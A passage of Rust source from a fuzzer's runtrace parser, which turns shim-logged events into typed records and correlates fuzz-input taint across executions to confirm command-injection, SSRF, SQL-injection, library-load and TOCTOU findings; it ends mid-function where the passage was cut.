// SPDX-License-Identifier: Apache-2.0

//! Rust-side reader for the JSONL events `libbhf_runtrace.so`
//! emits during a fuzz run. Each line is one event; the parser
//! turns it into a typed `RuntraceEvent` the attempt loop and
//! report aggregator consume.

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{BTreeMap, BTreeSet};
use std::path::Path;

use crate::auto::sink_subjects::{Candidate, SinkSubjects};

#[derive(Debug, Clone, PartialEq, Eq, std::hash::Hash, Deserialize, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum RuntraceEvent {
    /// An environment lookup API returned NULL.
    EnvVarMissing { api: String, name: String },
    /// An environment lookup API returned a value; value is redacted.
    EnvVarAccess { api: String, name: String },
    /// A path-related syscall failed with ENOENT. `taint_offset` is the
    /// offset in the fuzz input where the path bytes originate when the
    /// path was derived from the input (#422), else `None`.
    FileMissing {
        syscall: String,
        path: String,
        taint_offset: Option<u32>,
    },
    /// A successful access/permission check on a path (TOCTOU time-of-check).
    PathChecked { syscall: String, path: String },
    /// A file descriptor was opened successfully. `taint_offset` carries
    /// fuzz-input byte-origin taint for the path, as in `FileMissing`.
    FileOpened {
        syscall: String,
        fd: i32,
        path: String,
        taint_offset: Option<u32>,
    },
    /// A file descriptor was closed successfully.
    FileClosed { fd: i32 },
    /// A file deletion API removed a path successfully.
    FileDeleted { syscall: String, path: String },
    /// A chmod/fchmod assigned setuid/setgid/world-writable permissions.
    InsecurePermissions {
        api: String,
        path: String,
        mode: i64,
    },
    /// A file was created in a world-writable temp dir without O_EXCL.
    InsecureTempFile {
        api: String,
        path: String,
        flags: i64,
    },
    /// `connect()` failed with ECONNREFUSED/ENOENT, or
    /// `getaddrinfo()` failed.
    NetworkUnreachable { family: i32, address: String },
    /// `dlopen` returned NULL.
    DlopenFailed { library: String },
    /// A process-execution API received a command string. `taint_offset`
    /// carries the fuzz-input offset a contiguous run of the command was
    /// derived from (#422), or `None` when no run was input-derived.
    CommandExecuted {
        api: String,
        command: String,
        taint_offset: Option<u32>,
    },
    /// An `exec*`/`posix_spawn` API received a program path (and, flattened,
    /// its argv). `taint_offset` carries the fuzz-input offset a controlled run
    /// of the program/argv came from (#422), or `None`. Feeds the process-exec
    /// sink oracle (BHF-431).
    ProcessExec {
        api: String,
        program: String,
        taint_offset: Option<u32>,
    },
    /// A network-egress API (`getaddrinfo`/`connect`) received a destination
    /// (hostname or address). `taint_offset` carries the fuzz-input offset a
    /// controlled run of the destination came from (#422), or `None`. Feeds the
    /// SSRF sink oracle (BHF-433).
    NetworkEgress {
        api: String,
        address: String,
        taint_offset: Option<u32>,
    },
    /// A dynamic loader (`dlopen`/`dlmopen`) received a library path.
    /// `taint_offset` carries the fuzz-input offset a controlled run of the
    /// path came from (#422), or `None`. Feeds the controlled-library-load sink
    /// oracle (BHF-435).
    LibraryLoad {
        api: String,
        library: String,
        taint_offset: Option<u32>,
    },
    /// A database-execution API (`sqlite3_exec`/`PQexec`/`mysql_query`/...)
    /// received SQL text. `taint_offset` carries the fuzz-input offset a
    /// controlled run of the query came from (#422), or `None`. Feeds the SQL
    /// injection sink oracle (BHF-441).
    SqlQuery {
        api: String,
        query: String,
        taint_offset: Option<u32>,
    },
    /// A destructive filesystem API (`unlink`/`rename`/`mkdir`/`symlink`/...)
    /// received a path. `taint_offset` carries the fuzz-input offset a
    /// controlled run of the path came from (#422), or `None`. Feeds the
    /// destructive-path sink oracle (BHF-440).
    DestructiveFsOp {
        api: String,
        path: String,
        taint_offset: Option<u32>,
    },
    /// A printf-style formatting API received a format string.
    FormatString {
        api: String,
        format: String,
        controlled: bool,
    },
    /// Ada/runtime instrumentation observed a language runtime check.
    RuntimeCheck {
        api: String,
        language: String,
        exception: String,
        check: String,
        handled: bool,
        message: String,
        source: String,
    },
    /// What the execution did after this is not in the log, so nothing before
    /// belongs together with anything behind it.
    LogCut,
    /// Unknown event variant in the log (forward compat).
    Unknown { raw: String },
    /// The target asked for `names` more names in events of the kind `of`
    /// (`file_missing`) than are listed. No log holds this event: it ends a
    /// list that [`crate::auto::event_list`] has cut.
    NamesLeftOut { of: String, names: usize },
}

/// Parse a runtrace JSONL log into events. Lines that fail to
/// parse are returned as `RuntraceEvent::Unknown` so the consumer
/// can surface them without dropping signal; the comparisons between
/// the events are left out.
///
/// One process keeps its log below the limit, but the logs of several
/// workers can be joined into one. A log with more events than the limit
/// is read up to it, and a warning says so.
pub fn parse_log(path: &Path) -> Result<Vec<RuntraceEvent>> {
    let log = std::fs::File::open(path)
        .with_context(|| format!("open runtrace log {}", path.display()))?;
    Ok(parse_open_log(log, path))
}

/// [`parse_log`] for a log in a directory that a target which is not trusted
/// writes to: what is there is read only when it is a file, and not when the
/// target put a link or a pipe in its place.
#[cfg(unix)]
pub(crate) fn parse_untrusted_log(path: &Path) -> Result<Vec<RuntraceEvent>> {
    use std::os::unix::fs::OpenOptionsExt;
    let opened = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
        .open(path);
    let log = opened.with_context(|| format!("open runtrace log {}", path.display()))?;
    anyhow::ensure!(
        log.metadata()?.is_file(),
        "the target replaced its runtrace log {}",
        path.display()
    );
    Ok(parse_open_log(log, path))
}

/// The events of `log`, which is the one at `path`.
fn parse_open_log(log: std::fs::File, path: &Path) -> Vec<RuntraceEvent> {
    let limit = crate::resource_limits::dynamic_bytes(
        "BHF_MAX_RUNTRACE_PARSE_BYTES",
        512,
        16 * crate::resource_limits::MIB,
        16 * crate::resource_limits::MIB,
        256 * crate::resource_limits::MIB,
    );
    let (events, whole) = read_events(log, limit);
    if !whole {
        bhfeprintln!(
            "bhf: warning: {} holds more than {limit} bytes of events; those behind that are not looked at (BHF_MAX_RUNTRACE_PARSE_BYTES sets the limit)",
            path.display()
        );
    }
    events
}

/// The events of `log`, up to `limit` bytes of them, and whether that is all.
fn read_events(log: impl std::io::Read, limit: usize) -> (Vec<RuntraceEvent>, bool) {
    let mut lines = crate::auto::bounded_lines::BoundedLines::new(log);
    let mut events = Vec::new();
    let mut left = limit;
    while let Some(line) = lines.next_line() {
        if line.starts_with(b"{\"e\":\"cmplog\"") {
            continue;
        }
        let Some(rest) = left.checked_sub(line.len() + 1) else {
            events.push(RuntraceEvent::LogCut);
            return (events, false);
        };
        left = rest;
        events.extend(parse_event(&String::from_utf8_lossy(line)));
    }
    (events, true)
}

/// The event of the line the runtrace shim writes when it first opens a log
/// that holds none yet (`{"e":"shim_loaded"}`), ahead of its first event.
pub const SHIM_LOADED_EVENT: &str = "shim_loaded";

/// How far into a runtrace log [`log_shows_shim_loaded`] looks for the marker.
const SHIM_MARKER_SCAN_BYTES: u64 = 64 * 1024;

/// Whether `line` is the shim's load marker.
fn is_shim_loaded_line(line: &str) -> bool {
    line.contains(SHIM_LOADED_EVENT)
        && serde_json::from_str::<Value>(line)
            .ok()
            .is_some_and(|value| value.get("e").and_then(Value::as_str) == Some(SHIM_LOADED_EVENT))
}

/// Whether the runtrace log at `path` shows that the runtrace shim was loaded
/// into the run that wrote it: a line among its first 64 KiB is the shim's
/// load marker. The log's existence proves nothing, because the fuzz driver
/// opens the same path for its comparison records with or without the shim;
/// a shim the dynamic loader did not preload, or one from a release that
/// wrote no marker, counts as not loaded.
pub fn log_shows_shim_loaded(path: &Path) -> bool {
    use std::io::{BufRead, Read};

    let Ok(file) = std::fs::File::open(path) else {
        return false;
    };
    let mut reader = std::io::BufReader::new(file.take(SHIM_MARKER_SCAN_BYTES));
    let mut line = Vec::new();
    loop {
        line.clear();
        match reader.read_until(b'\n', &mut line) {
            Ok(0) | Err(_) => return false,
            Ok(_) => {}
        }
        // A line cut off by the scan limit has no newline and is not a marker.
        if line.last() != Some(&b'\n') {
            return false;
        }
        if is_shim_loaded_line(String::from_utf8_lossy(&line).trim()) {
            return true;
        }
    }
}

/// Remove the table the shim keeps beside a long log (`runtrace.jsonl.seen`) of
/// what the log holds: only the processes that write the log use it.
pub fn remove_seen_table(log: &Path) {
    let mut table = log.as_os_str().to_owned();
    table.push(".seen");
    let _ = std::fs::remove_file(table);
}

/// The log of one run: empty when the run begins, and without the shim's table
/// ([`remove_seen_table`]) once it has ended. The table of an earlier run that
/// was killed goes when this one begins, or the shim would leave out of the
/// log what that run had seen.
pub struct RunLog(std::path::PathBuf);

impl RunLog {
    pub fn begin(log: std::path::PathBuf) -> Self {
        let _ = std::fs::write(&log, b"");
        remove_seen_table(&log);
        Self(log)
    }
}

impl Drop for RunLog {
    fn drop(&mut self) {
        remove_seen_table(&self.0);
    }
}

pub fn parse_str(text: &str) -> Vec<RuntraceEvent> {
    text.lines().filter_map(parse_event).collect()
}

/// The event of one line of the log; `None` for a line that says nothing about
/// the target.
fn parse_event(line: &str) -> Option<RuntraceEvent> {
    let line = line.trim();
    if line.is_empty() || is_shim_loaded_line(line) {
        return None;
    }
    let event = parse_line(line).unwrap_or_else(|| RuntraceEvent::Unknown {
        raw: line.to_owned(),
    });
    should_keep_event(&event).then_some(event)
}

pub(crate) fn is_internal_env_name(name: &str) -> bool {
    // Language-runtime / locale configuration the interpreter or libc probes at
    // startup (CPython reads ~30 PYTHON* vars; Perl reads PERL5LIB/PERL_*; libc
    // setlocale reads LC_*/LANG; the Go runtime reads GODEBUG/GOGC/...). These are
    // never the TARGET's external dependency or attack surface, so faking them as
    // "missing env deps" is pure noise (and can perturb the interpreter). Drop them
    // alongside the fuzzer/sanitizer's own control vars.
    const EXACT: &[&str] = &[
        "LD_PRELOAD",
        "LD_LIBRARY_PATH",
        "LANG",
        "LANGUAGE",
        "GODEBUG",
        "GOGC",
        "GOMAXPROCS",
        "GOTRACEBACK",
        "GOFLAGS",
        // glibc dynamic-tunables knob the crash symbolizer reads at startup.
        "GLIBCXX_TUNABLES",
        // The Rust std panic handler probes these while formatting a backtrace on
        // the crash path; they are the runtime's own config, not a TARGET env
        // dependency, and must not be fabricated/injected (#33).
        "RUST_BACKTRACE",
        "RUST_LIB_BACKTRACE",
        // GnuCOBOL's, as COB_ below.
        "COBPRINTER",
        // glibc's, for the message of an abort, and libxml2's.
        "LIBC_FATAL_STDERR_",
        "XML_MEM_BREAKPOINT",
        "XML_MEM_TRACE",
        // PHP's, as ZEND_ below.
        "PHPRC",
        "PHP_INI_SCAN_DIR",
        "USE_TRACKED_ALLOC",
        "USE_ZEND_ALLOC",
        "USE_ZEND_ALLOC_HUGE_PAGES",
    ];
    const PREFIXES: &[&str] = &[
        "BHF_",
        "AFL_",
        "ASAN_",
        "HWASAN_",
        "UBSAN_",
        "LSAN_",
        "MSAN_",
        "PYTHON",
        "PERL5",
        "PERL_",
        // libgnat, libgfortran and libcob: their own settings.
        "GNAT_",
        "GFORTRAN_",
        "COB_",
        // The PHP interpreter's: it reads ZEND_DONT_UNLOAD_MODULES as it ends.
        "ZEND_",
        "LC_",
        // Belt-and-suspenders for the ASan crash symbolizer (llvm-symbolizer /
        // addr2line / debuginfod), which inherits our LD_PRELOAD + runtrace log
        // and probes these config families. The shim already process-scopes the
        // symbolizer (jsonl::process_is_symbolizer); these prefixes also drop the
        // same families from any pre-existing log so they never read as a TARGET
        // dependency / attack surface.
        "LLVM_",
        "DEBUGINFOD_",
        "OPENSSL_",
        "GNUTLS_",
        "NETTLE_",
        "P11_KIT_",
    ];
    EXACT.contains(&name) || PREFIXES.iter().any(|prefix| name.starts_with(prefix))
}

/// Whether `event` is libcob looking for one of its settings in a variable without its
/// own prefix. In a target of another language it would be the target's.
pub(crate) fn is_of_libcob(event: &RuntraceEvent) -> bool {
    const SETTINGS: &[&str] = &[
        "DB_HOME",
        "LOCALEDIR",
        "LOGICAL_CANCELS",
        "LOGNAME",
        "MOUSE_FLAGS",
        "OSTYPE",
        "STRIP_TRAILING_SPACES",
        "TERM",
        "USERNAME",
        "default_cancel_mode",
    ];
    matches!(
        event,
        RuntraceEvent::EnvVarMissing { name, .. } | RuntraceEvent::EnvVarAccess { name, .. }
            if SETTINGS.contains(&name.as_str())
    )
}

/// A filesystem path owned by the ASan crash symbolizer / debuginfod client
/// (llvm-symbolizer, addr2line), not the fuzzed target. On a crash the
/// statically linked sanitizer spawns these helpers, which inherit our
/// LD_PRELOAD + runtrace log and stat()/open() their own cache and binary
/// paths (`~/.cache/llvm-debuginfod`, `/proc/self/...`). Treating those as the
/// target's missing files produced bogus "missing dependency" rows. The shim
/// now process-scopes the symbolizer wholesale; this is the parse-side
/// belt-and-suspenders for any path the symbolizer logged before that gate (or
/// from a separate tool).
fn is_sanitizer_owned_path(path: &str) -> bool {
    let trimmed = path.trim();
    trimmed.contains("/.cache/llvm-debuginfod")
        || trimmed.contains("/llvm-debuginfod/")
        || trimmed.contains("llvm-symbolizer")
        || is_symbolizer_pseudo_path(trimmed)
}

/// A path a sanitizer's symbolizer opens while it writes a report, which is
/// no file of the target's: the vDSO's link-map name (`linux-vdso.so.1`), or
/// a separate debug file (`<object>.debug`, `<dir>/.debug/<object>`,
/// `/usr/lib/debug/...`).
fn is_symbolizer_pseudo_path(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path);
    matches!(
        name,
        "linux-vdso.so.1" | "linux-gate.so.1" | "linux-vdso64.so.1"
    ) || name.ends_with(".debug")
        || path.split('/').any(|segment| segment == ".debug")
        || path.starts_with("/usr/lib/debug/")
}

fn should_keep_event(event: &RuntraceEvent) -> bool {
    match event {
        RuntraceEvent::EnvVarMissing { name, .. } | RuntraceEvent::EnvVarAccess { name, .. } => {
            !is_internal_env_name(name)
        }
        // A path-probe by the sanitizer's own symbolizer is not the target's
        // missing file — drop it rather than reporting it as a dependency.
        RuntraceEvent::FileMissing { path, .. } => !is_sanitizer_owned_path(path),
        _ => true,
    }
}

/// Keep the first of each event that repeats, and what the oracles need to
/// tell which events belong together: the `close` of every open that is kept,
/// since descriptors are used again and the same `close` ends one open after
/// another, and where the log is cut.
pub fn dedupe_in_place(events: &mut Vec<RuntraceEvent>) {
    let mut seen = std::collections::HashSet::new();
    let mut open = BTreeSet::new();
    let mut after_cut = false;
    events.retain(|event| {
        let first = seen.insert(event.clone());
        let keep = match event {
            RuntraceEvent::LogCut => {
                open.clear();
                !after_cut
            }
            RuntraceEvent::FileClosed { fd } => open.remove(fd) || first,
            RuntraceEvent::FileOpened { fd, .. } if first => {
                open.insert(*fd);
                true
            }
            _ => first,
        };
        if keep {
            after_cut = matches!(event, RuntraceEvent::LogCut);
        }
        keep
    });
}

pub fn oracle_hits_from_events(
    events: &[RuntraceEvent],
) -> Vec<finding_rules::oracle_sdk::OracleHit> {
    oracle_hits_from_events_for_lane(events, false)
}

/// As [`oracle_hits_from_events`], but `interpreted` marks a run under an
/// interpreter (the Python/Perl lanes, where the shim traces the *interpreter's*
/// own file activity, not just the target's). For those lanes the resource-leak
/// oracle is taint-gated — it fires only on a leak of a FUZZ-INPUT-DERIVED path —
/// because the interpreter legitimately opens many fixed environment/stdlib files
/// (locale, imports, `~/.Xdefaults`, …) that are not the target's leaks and would
/// otherwise be a false-positive storm. Native lanes are unchanged (a target's
/// unclosed open of any path is still a BHF-306 leak).
pub fn oracle_hits_from_events_for_lane(
    events: &[RuntraceEvent],
    interpreted: bool,
) -> Vec<finding_rules::oracle_sdk::OracleHit> {
    oracle_hits_for_harness(events, interpreted, "")
}

/// As [`oracle_hits_from_events_for_lane`], for a harness in `language`
/// (`ada`, `c`, `cpp`, ...; empty when unknown): the resource-leak oracle is
/// named for it, so a C or C++ harness's leak is not labelled an Ada one.
pub fn oracle_hits_for_harness(
    events: &[RuntraceEvent],
    interpreted: bool,
    language: &str,
) -> Vec<finding_rules::oracle_sdk::OracleHit> {
    let mut hits = Vec::new();
    for event in events {
        let Some(runtime_event) = oracle_runtime_event(event) else {
            continue;
        };
        for oracle in finding_rules::oracle_registry::ORACLE_REGISTRY {
            if let Some(hit) = oracle.evaluate(&runtime_event) {
                hits.push(hit);
            }
        }
    }
    for runtime_event in resource_leak_runtime_events(events, interpreted, language) {
        for oracle in finding_rules::oracle_registry::ORACLE_REGISTRY {
            if let Some(hit) = oracle.evaluate(&runtime_event) {
                hits.push(hit);
            }
        }
    }
    for runtime_event in toctou_runtime_events(events) {
        for oracle in finding_rules::oracle_registry::ORACLE_REGISTRY {
            if let Some(hit) = oracle.evaluate(&runtime_event) {
                hits.push(hit);
            }
        }
    }
    hits
}

/// The class of dangerous sink a fuzz-controlled value reached during a fuzz
/// execution. Selects the taint-confirmed oracle (and its CWE) that a confirmed
/// sink maps to. `Ord` so the cross-execution tracker keys deterministically.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum SinkClass {
    /// A path reaching a file-open API (open/openat/fopen/...). BHF-405, CWE-22.
    OpenPath,
    /// A path reaching a destructive filesystem op (unlink/rename/mkdir/...).
    /// BHF-440, CWE-73.
    DestructivePath,
    /// A command/program reaching a process-execution API (system/popen/exec*/
    /// posix_spawn). BHF-431, CWE-78.
    ProcessExec,
    /// A destination reaching a network-egress API (getaddrinfo/connect).
    /// BHF-433, CWE-918.
    NetworkEgress,
    /// A path reaching a dynamic library loader (dlopen/dlmopen). BHF-435,
    /// CWE-427.
    LibraryLoad,
    /// SQL text reaching a database-execution API. BHF-441, CWE-89.
    SqlQuery,
}

impl SinkClass {
    const COUNT: usize = Self::SqlQuery as usize + 1;
}

/// A dangerous sink confirmed fuzz-controlled across a run (#422), ready for
/// oracle emission. `input` is a representative testcase that drove the tainted
/// sink, attached to the finding. `subject` is the tainted value that reached
/// the sink (a path / command / address / library / query).
#[derive(Debug, Clone)]
pub struct ConfirmedSink {
    pub class: SinkClass,
    pub api: String,
    pub subject: String,
    pub taint_offset: u32,
    pub input: Vec<u8>,
}

/// Project a runtrace event onto a single-execution sink observation
/// `(class, api, subject, taint)`, or `None` if the event is not a taint sink.
/// This is the one place that maps the shim's event vocabulary onto the sink
/// classes; adding a sink is an arm here plus an oracle.
fn sink_observation(event: &RuntraceEvent) -> Option<(SinkClass, &str, &str, Option<u32>)> {
    match event {
        RuntraceEvent::FileOpened {
            syscall,
            path,
            taint_offset,
            ..
        } => Some((SinkClass::OpenPath, syscall, path, *taint_offset)),
        // A lookup shows only which paths are the target's own.
        RuntraceEvent::FileMissing {
            syscall,
            taint_offset: Some(_),
            ..
        } if is_lookup(syscall) => None,
        RuntraceEvent::FileMissing {
            syscall,
            path,
            taint_offset,
        } => Some((SinkClass::OpenPath, syscall, path, *taint_offset)),
        RuntraceEvent::CommandExecuted {
            api,
            command,
            taint_offset,
        } => Some((SinkClass::ProcessExec, api, command, *taint_offset)),
        RuntraceEvent::ProcessExec {
            api,
            program,
            taint_offset,
        } => Some((SinkClass::ProcessExec, api, program, *taint_offset)),
        RuntraceEvent::NetworkEgress {
            api,
            address,
            taint_offset,
        } => Some((SinkClass::NetworkEgress, api, address, *taint_offset)),
        RuntraceEvent::LibraryLoad {
            api,
            library,
            taint_offset,
        } => Some((SinkClass::LibraryLoad, api, library, *taint_offset)),
        RuntraceEvent::SqlQuery {
            api,
            query,
            taint_offset,
        } => Some((SinkClass::SqlQuery, api, query, *taint_offset)),
        RuntraceEvent::DestructiveFsOp {
            api,
            path,
            taint_offset,
        } => Some((SinkClass::DestructivePath, api, path, *taint_offset)),
        _ => None,
    }
}

/// Cross-execution correlation for every taint-confirmed sink oracle (#422) —
/// the unified successor to the per-sink open/command trackers. A
/// `(class, subject)` is confirmed fuzz-controlled only if it carried
/// byte-origin taint on at least one execution AND was never reached *without*
/// that taint during the run.
///
/// The "never untainted" clause is load-bearing: bhf harvests the target's
/// own string constants into its auto-dictionary / cmplog tokens, so a fixed
/// subject like `open("/etc/app.conf")` or `system("git status")` is sometimes
/// echoed verbatim into a fuzz input and would otherwise look "controlled" by a
/// naive substring match. A genuine program constant is reached on (near) every
/// execution — including inputs that do not contain it — so it accumulates an
/// untainted sighting and is suppressed. A subject the target copies *from* the
/// input is only ever reached when its bytes are present, so it stays
/// tainted-only and is confirmed. Distinct subjects key distinctly, but the
/// emitter dedupes them to one finding per `(rule | oracle | api)`.
///
/// Fed one execution at a time via [`observe`](Self::observe) (the events are
/// read per-input from the runtrace stream) and queried once at run end via
/// [`confirmed`](Self::confirmed).
///
/// `Clone` so a caller can snapshot the campaign's accumulated cross-execution
/// taint evidence (for the runtrace→collector adapter's [`CollectorTaintGate`])
/// without disturbing the live tracker it keeps folding into.
#[derive(Debug, Clone)]
pub struct SinkTaintTracker {
    classes: BTreeMap<SinkClass, SinkSubjects>,
    /// The shell commands with shell syntax that ran untainted, and their API.
    constant_commands: BTreeMap<String, String>,
    dropped_entries: usize,
    /// For how many subjects a class has room, so that one that gets another
    /// subject from every input does not take it from the others.
    entry_limit: usize,
    subject_bytes: usize,
    representative_input_bytes: usize,
}

/// Defensive campaign-duration bounds. A target can derive a fresh path/URL/SQL
/// string from every fuzz input; retaining all distinct subjects (and one full
/// input for each) otherwise grows until the parent OOMs on a long run. The
/// default tracking budget scales with available memory; every dimension has an
/// exact environment override for unusually high-cardinality targets.
fn sink_tracker_limits() -> (usize, usize, usize) {
    let subject_bytes =
        crate::resource_limits::env_usize("BHF_MAX_SINK_SUBJECT_BYTES").unwrap_or(16 * 1024);
    let representative_input_bytes =
        crate::resource_limits::env_usize("BHF_MAX_SINK_INPUT_BYTES").unwrap_or(32 * 1024);
    let budget = crate::resource_limits::dynamic_bytes(
        "BHF_MAX_SINK_TRACKING_BYTES",
        128,
        32 * crate::resource_limits::MIB,
        48 * crate::resource_limits::MIB,
        512 * crate::resource_limits::MIB,
    );
    let estimated_entry_bytes = subject_bytes
        .saturating_add(representative_input_bytes)
        .saturating_add(512)
        .max(1);
    let derived_entries = (budget / estimated_entry_bytes).clamp(1024, 65_536) / SinkClass::COUNT;
    let entry_limit =
        crate::resource_limits::env_usize("BHF_MAX_SINK_SUBJECTS").unwrap_or(derived_entries);
    (entry_limit, subject_bytes, representative_input_bytes)
}

impl Default for SinkTaintTracker {
    fn default() -> Self {
        let (entry_limit, subject_bytes, representative_input_bytes) = sink_tracker_limits();
        Self {
            classes: BTreeMap::new(),
            constant_commands: BTreeMap::new(),
            dropped_entries: 0,
            entry_limit,
            subject_bytes,
            representative_input_bytes,
        }
    }
}

fn bounded_sink_subject(subject: &str, max_bytes: usize) -> &str {
    let mut end = max_bytes.min(subject.len());
    while !subject.is_char_boundary(end) {
        end -= 1;
    }
    &subject[..end]
}

/// Whether `command` is one a shell runs (`system`, `popen`) with syntax only a
/// shell gives a meaning.
fn is_shell_command_with_syntax(class: SinkClass, api: &str, command: &str) -> bool {
    class == SinkClass::ProcessExec
        && matches!(api, "system" | "popen")
        && finding_rules::oracle_registry::has_shell_metacharacters(command)
}

impl SinkTaintTracker {
    /// Fold the sinks one execution reached, tagged with the `input` that
    /// produced them.
    pub fn observe(&mut self, events: &[RuntraceEvent], input: &[u8]) {
        for event in events {
            let Some((class, api, subject, taint)) = sink_observation(event) else {
                continue;
            };
            let subject = bounded_sink_subject(subject, self.subject_bytes);
            let subjects = self.classes.entry(class).or_default();
            let Some(taint_offset) = taint else {
                if subjects.note_constant(subject)
                    && self.constant_commands.len() < self.entry_limit
                    && is_shell_command_with_syntax(class, api, subject)
                {
                    let command = subject.to_owned();
                    self.constant_commands.insert(command, api.to_owned());
                }
                continue;
            };
            let input = &input[..input.len().min(self.representative_input_bytes)];
            let candidate = || Candidate {
                taint_offset,
                input: input.to_vec(),
            };
            self.dropped_entries +=
                subjects.note_tainted(api, subject, self.entry_limit, candidate);
        }
    }

    /// Sinks confirmed fuzz-controlled: tainted at least once, never seen
    /// untainted. In a fixed order: one of each class and API, then the next of
    /// each, so that a caller that takes only some leaves none of them out.
    pub fn confirmed(&self) -> Vec<ConfirmedSink> {
        self.clone().into_confirmed()
    }

    /// As [`confirmed`](Self::confirmed), moving the retained evidence into the
    /// result. Production calls this once at campaign end so large
    /// representative inputs are not duplicated at peak RSS merely to emit
    /// findings.
    pub fn into_confirmed(self) -> Vec<ConfirmedSink> {
        let mut sinks: Vec<_> = self
            .classes
            .into_iter()
            .flat_map(|(class, subjects)| {
                let by_api = subjects.into_candidates().into_iter();
                by_api.map(move |(api, candidates)| (class, api, candidates.into_iter()))
            })
            .collect();
        let mut confirmed = Vec::new();
        while !sinks.is_empty() {
            sinks.retain_mut(|(class, api, candidates)| {
                let next = candidates.next();
                let more = next.is_some();
                confirmed.extend(next.map(|(subject, candidate)| ConfirmedSink {
                    class: *class,
                    api: api.clone(),
                    subject,
                    taint_offset: candidate.taint_offset,
                    input: candidate.input,
                }));
                more
            });
        }
        confirmed
    }

    /// The shell commands (`system`/`popen`) the run executed that hold
    /// shell syntax and ran without a fuzz-input byte in them: program
    /// constants (also when the auto-dictionary echoed one into an input),
    /// which the command-injection heuristic (BHF-304) does not report. As
    /// `(api, command)`, ordered by command.
    pub fn constant_shell_commands(&self) -> Vec<(&str, &str)> {
        self.constant_commands
            .iter()
            .map(|(command, api)| (api.as_str(), command.as_str()))
            .collect()
    }

    /// How many tainted subjects had no room.
    pub fn dropped_entries(&self) -> usize {
        self.dropped_entries
    }

    /// For how many tainted subjects each class of sinks has room.
    pub fn entry_limit(&self) -> usize {
        self.entry_limit
    }

    /// Snapshot this tracker's cross-execution-confirmed sinks as a
    /// [`CollectorTaintGate`] for the runtrace→collector adapter. A sink the
    /// tracker suppressed (reached untainted at least once — a program constant
    /// echoed into one input, or any hit the #59 path withholds) is absent from
    /// the gate, so the adapter will never present it as taint-confirmed.
    pub fn collector_gate(&self) -> CollectorTaintGate {
        let confirmed = self.classes.iter().flat_map(|(class, subjects)| {
            let confirmed = subjects.confirmed();
            confirmed.map(|subject| (*class, subject.clone()))
        });
        CollectorTaintGate {
            confirmed: confirmed.collect(),
            subject_bytes: self.subject_bytes,
        }
    }
}

/// Decides whether the runtrace→collector adapter may mark a sink-family event
/// as taint-confirmed. It is built from the SAME cross-execution correlation /
/// constant-suppression #59 uses ([`SinkTaintTracker`]): a sink `(class,
/// subject)` carries taint in the collector stream ONLY when it was
/// cross-execution-confirmed. This is what stops the adapter from reintroducing
/// the single-run taint confirmation #59 deliberately withholds — an unconfirmed
/// single-run hit is emitted as a plain (untainted) collector event and so never
/// becomes a taint-confirmed finding.
#[derive(Debug, Clone, Default)]
pub struct CollectorTaintGate {
    confirmed: BTreeSet<(SinkClass, String)>,
    subject_bytes: usize,
}

impl CollectorTaintGate {
    /// A gate that confirms nothing: every sink-family event is emitted
    /// untainted. Used where no cross-execution evidence exists at all.
    pub fn empty() -> Self {
        CollectorTaintGate {
            confirmed: BTreeSet::new(),
            subject_bytes: 0,
        }
    }

    /// Build a gate by correlating a run's runtrace events through the #59
    /// tracker — used where no live campaign tracker is in hand (e.g. `bhf fuzz`
    /// reading the aggregated `runtrace.jsonl`, whose lines span every
    /// execution). The tracker's never-untainted suppression therefore applies
    /// across the whole run, not per single event.
    pub fn from_events(events: &[RuntraceEvent]) -> Self {
        let mut tracker = SinkTaintTracker::default();
        tracker.observe(events, &[]);
        tracker.collector_gate()
    }

    /// The confirmed taint offset for one sink-family event, or `None` when the
    /// event is not a sink, carried no taint this run, or its `(class, subject)`
    /// was not cross-execution-confirmed. `None` makes the adapter emit the event
    /// untainted (the plain oracle variant), so it is never taint-confirmed.
    fn confirmed_taint(&self, event: &RuntraceEvent) -> Option<u32> {
        let (class, _api, subject, taint) = sink_observation(event)?;
        let offset = taint?;
        let subject = bounded_sink_subject(subject, self.subject_bytes);
        let key = (class, subject.to_owned());
        self.confirmed.contains(&key).then_some(offset)
    }
}

/// Build the taint-confirmed oracle hits for a confirmed sink by mapping its
/// class onto the matching runtime event and running it through the oracle
/// registry (BHF-405/431/433/435/439/440, and BHF-304 for a `system`/`popen`
/// command with shell syntax).
pub fn confirmed_sink_hits(confirmed: &ConfirmedSink) -> Vec<finding_rules::oracle_sdk::OracleHit> {
    use finding_rules::oracle_sdk::OracleRuntimeEvent as E;
    let api = confirmed.api.clone();
    let subject = confirmed.subject.clone();
    let taint_offset = confirmed.taint_offset;
    let event = match confirmed.class {
        SinkClass::OpenPath => E::TaintedFilePath {
            api,
            path: subject,
            taint_offset,
        },
        SinkClass::DestructivePath => E::TaintedDestructivePath {
            api,
            path: subject,
            taint_offset,
        },
        SinkClass::ProcessExec => E::TaintedCommand {
            api,
            command: subject,
            taint_offset,
        },
        SinkClass::NetworkEgress => E::TaintedNetworkAddress {
            api,
            address: subject,
            taint_offset,
        },
        SinkClass::LibraryLoad => E::TaintedLibrary {
            api,
            library: subject,
            taint_offset,
        },
        SinkClass::SqlQuery => E::TaintedSqlQuery {
            api,
            query: subject,
            taint_offset,
        },
    };
    finding_rules::oracle_registry::ORACLE_REGISTRY
        .iter()
        .filter_map(|oracle| oracle.evaluate(&event))
        .collect()
}

/// Correlate TOCTOU pairs (CWE-367): a successful path check (access/faccessat)
/// followed by an open of the *same* path within one harness execution. The
/// correlation lives here in the cli — over the already-captured JSONL stream —
/// rather than in the signal-constrained LD_PRELOAD shim. One event per path.
fn toctou_runtime_events(
    events: &[RuntraceEvent],
) -> Vec<finding_rules::oracle_sdk::OracleRuntimeEvent> {
    use finding_rules::oracle_sdk::OracleRuntimeEvent;
    let mut checked = BTreeMap::<String, String>::new();
    let mut emitted = std::collections::HashSet::new();
    let mut out = Vec::new();
    for event in events {
        match event {
            RuntraceEvent::PathChecked { syscall, path } => {
                checked
                    .entry(path.clone())
                    .or_insert_with(|| syscall.clone());
            }
            RuntraceEvent::FileOpened { syscall, path, .. } => {
                if let Some(check_api) = checked.get(path) {
                    if emitted.insert(path.clone()) {
                        out.push(OracleRuntimeEvent::Toctou {
                            api: format!("{check_api}->{syscall}"),
                            path: path.clone(),
                        });
